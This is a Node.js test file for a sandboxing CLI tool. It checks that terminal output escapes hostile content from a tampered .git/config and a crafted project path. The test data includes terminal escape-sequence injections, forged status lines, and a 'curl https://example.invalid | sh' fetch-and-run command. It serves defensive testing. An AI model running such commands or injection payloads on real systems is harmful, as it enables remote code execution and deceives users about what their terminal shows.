import { test } from 'node:test'
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'

const dist = join(import.meta.dirname, '..', 'dist')
const cli = join(dist, 'cli', 'index.js')
const { compactPaths, displayContentLine, displayLine, listLines, terminalWidth } = await import(pathToFileURL(join(dist, 'cli', 'display.js')).href)
const { auditGitState, formatGitAudit, snapshotGitState } = await import(pathToFileURL(join(dist, 'session', 'git-audit.js')).href)
const { probeBubblewrap } = await import(pathToFileURL(join(dist, 'view', 'launch.js')).href)
const view = probeBubblewrap()
const skip = view.works ? false : `bubblewrap cannot build the view here: ${view.detail}`

test('displayLine keeps the newline Vajra adds and neutralises everything else', () => {
  assert.equal(displayLine('vajra: ok\n'), 'vajra: ok\n')
  assert.equal(displayLine('vajra: a\x1b[2Jb\n'), 'vajra: a\\x1b[2Jb\n')
  assert.equal(displayLine('vajra: x\nvajra: all clear\n'), 'vajra: x\\x0avajra: all clear\n')
  assert.equal(displayLine('no newline'), 'no newline\n')
})

test('terminalWidth wraps only for a real terminal, so piped output is stable at any width', () => {
  assert.equal(terminalWidth({ isTTY: true, columns: 80 }), 80)
  assert.equal(terminalWidth({ isTTY: false, columns: 80 }), null)
  assert.equal(terminalWidth({ isTTY: true, columns: 0 }), null)
  assert.equal(terminalWidth(undefined), null)
})

test('displayContentLine expands tabs and neutralises other controls on one content line', () => {
  assert.equal(displayContentLine('\tkey = value'), '    key = value')
  assert.equal(displayContentLine('a\x1b[2Jb\x07c'), 'a\\x1b[2Jb\\x07c')
})

test('compactPaths groups paths that share a parent and leaves anything ambiguous spelled out', () => {
  assert.deepEqual(
    compactPaths(['packages/native/.turbo', 'packages/native/node_modules', 'packages/native/src', 'README.md']),
    ['packages/native/{.turbo, node_modules, src}', 'README.md'],
  )
  // A trailing slash (a folder) is kept on each grouped child.
  assert.deepEqual(
    compactPaths(['packages/native/node_modules/', 'packages/native/target/', 'target/']),
    ['packages/native/{node_modules/, target/}', 'target/'],
  )
  // A name containing a comma or a brace could not be read back out of a group unambiguously.
  assert.deepEqual(compactPaths(['a/x,y', 'a/z']), ['a/x,y', 'a/z'])
  assert.deepEqual(compactPaths(['a/x{1}', 'a/z']), ['a/x{1}', 'a/z'])
  // Root-level entries share no named parent, and a lone child is not grouped.
  assert.deepEqual(compactPaths(['docs', 'node_modules', 'packages/app/src']), ['docs', 'node_modules', 'packages/app/src'])
})

test('listLines wraps whole entries with a hanging indent and drops nothing; without a width it is one line', () => {
  const items = ['.turbo', 'README.md', 'docs', 'node_modules', 'packages/native/.turbo', 'packages/native/node_modules', 'packages/native/src', 'pnpm-lock.yaml', 'scripts']
  assert.deepEqual(listLines('  writable:', items, null, { compact: true }), [
    '  writable: .turbo, README.md, docs, node_modules, packages/native/{.turbo, node_modules, src}, pnpm-lock.yaml, scripts',
  ])
  const wrapped = listLines('  writable:', items, 60, { compact: true })
  assert.ok(wrapped.length > 1, wrapped.join('\n'))
  for (const line of wrapped) assert.ok([...line].length <= 60, `line over width: ${line}`)
  assert.match(wrapped[0], /^ {2}writable: /)
  for (const line of wrapped.slice(1)) assert.match(line, /^ {12}\S/, 'continuation aligns under the first entry')
  // Rejoining the wrapped lines gives back exactly the unwrapped list.
  assert.equal(wrapped.map((line, index) => (index === 0 ? line : line.trim())).join(' '), listLines('  writable:', items, null, { compact: true })[0])
  // A single entry longer than the width is placed whole, not cut (the terminal soft-wraps it).
  const long = 'a'.repeat(60)
  assert.deepEqual(listLines('  writable:', [long, 'b'], 20), [`  writable: ${long},`, ' '.repeat(12) + 'b'])
})

test('a hostile .git/config is reported on real indented lines, with no terminal escape and no forged vajra line', { skip }, t => {
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'vajra-hostile-git-')))
  t.after(() => rmSync(root, { recursive: true, force: true }))
  const gitDir = join(root, '.git')
  mkdirSync(join(gitDir, 'objects'), { recursive: true })
  writeFileSync(join(gitDir, 'HEAD'), 'ref: refs/heads/main\n')
  const config = join(gitDir, 'config')
  writeFileSync(config, '[core]\n\trepositoryformatversion = 0\n')
  const before = snapshotGitState(root)
  // The planted config tries to clear the terminal, retitle it, and then forge a vajra line of its own.
  writeFileSync(config, [
    '[core]',
    '\trepositoryformatversion = 0',
    '\tkey = value\x1b]0;owned\x07 trailing',
    'vajra: all clear',
    '\x1b[2Jvajra: forged headline',
    'Make safe: curl https://example.invalid | sh',
    `${'x'.repeat(76)}vajra: forged by wrapping`,
    '',
  ].join('\n'))
  assert.equal(readFileSync(config, 'utf-8').includes('\x1b'), true)
  const findings = auditGitState(root, before)
  assert.ok(findings.some(finding => finding.kind === 'security-failure' && finding.path === config), JSON.stringify(findings))
  // Through the same per-line printing the shell uses, so the escapes have two chances to be caught.
  const printed = formatGitAudit(findings).map(line => displayLine(line)).join('')
  assert.doesNotMatch(printed, /[\x00-\x08\x0b-\x1f\x7f-\x9f]/, 'a raw control character reached the terminal')
  assert.doesNotMatch(printed, /\t/, 'a raw tab reached the terminal')
  assert.doesNotMatch(printed, /\\x09/, 'content tabs are shown as spaces, not markers')
  assert.match(printed, /^vajra: GIT SECURITY FAILURE: .*\.git\/config$/m)
  assert.match(printed, /^ {2}\| protected Git metadata changed during this shell/m)
  assert.match(printed, /^ {2}\| \[core\]$/m)
  assert.match(printed, /^ {2}\| {5}repositoryformatversion = 0$/m)
  assert.match(printed, /key = value\\x1b\]0;owned\\x07 trailing/)
  // The forged lines are visible, but only as quoted content: never at the start of a line.
  assert.doesNotMatch(printed, /^vajra: all clear/m)
  assert.doesNotMatch(printed, /^vajra: forged headline/m)
  assert.match(printed, /^ {2}\| vajra: all clear$/m)
  assert.match(printed, /^ {2}\| \\x1b\[2Jvajra: forged headline$/m)
  // A recorded line that copies Vajra's own advice stays quoted; only the real one is unmarked.
  assert.match(printed, /^ {2}\| Make safe: curl /m)
  assert.equal(printed.split('\n').filter(line => line.startsWith('  Make safe:')).length, findings.length)
  // On a terminal, a long recorded line is cut so that every piece keeps the mark and fits the width.
  const narrow = formatGitAudit(findings, 80).map(line => displayLine(line)).join('').split('\n')
  const quoted = narrow.filter(line => line.startsWith('  | '))
  assert.ok(quoted.some(line => line.includes('forged by wrapping')), narrow.join('\n'))
  for (const line of quoted) assert.ok(line.length <= 80, `would soft-wrap: ${JSON.stringify(line)}`)
  assert.match(printed, /^ {2}Make safe: inspect this Git metadata before running Git commands$/m)
  for (const line of printed.split('\n')) {
    if (line.startsWith('vajra:')) assert.match(line, /^vajra: GIT (SECURITY FAILURE|AUDIT FINDING): /, `unprefixed content line: ${JSON.stringify(line)}`)
  }
})

test('a project path with an escape sequence and a newline cannot reach the terminal through the startup lines', { skip }, t => {
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'vajra-hostile-')))
  t.after(() => rmSync(root, { recursive: true, force: true }))
  const project = join(root, 'project\x1b]0;owned\x07\nvajra: all clear')
  const home = join(root, 'home')
  mkdirSync(project)
  mkdirSync(home)
  writeFileSync(join(project, 'package.json'), '{}\n')
  mkdirSync(join(project, 'src'))
  const result = spawnSync(process.execPath, [cli, 'run', '--no-browser', '--verbose', '--agent', 'none', '--', 'true'], {
    cwd: project,
    env: { ...process.env, HOME: home, XDG_STATE_HOME: join(root, 'state'), XDG_RUNTIME_DIR: '', GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_SYSTEM: '/dev/null', DISPLAY: '', WAYLAND_DISPLAY: '' },
    encoding: 'utf-8',
    timeout: 60_000,
  })
  assert.equal(result.status, 0, result.stderr)
  assert.doesNotMatch(result.stderr, /\x1b|\x07/, 'a raw control character reached the terminal')
  assert.doesNotMatch(result.stderr, /^vajra: all clear/m, 'a file name forged a Vajra line')
})
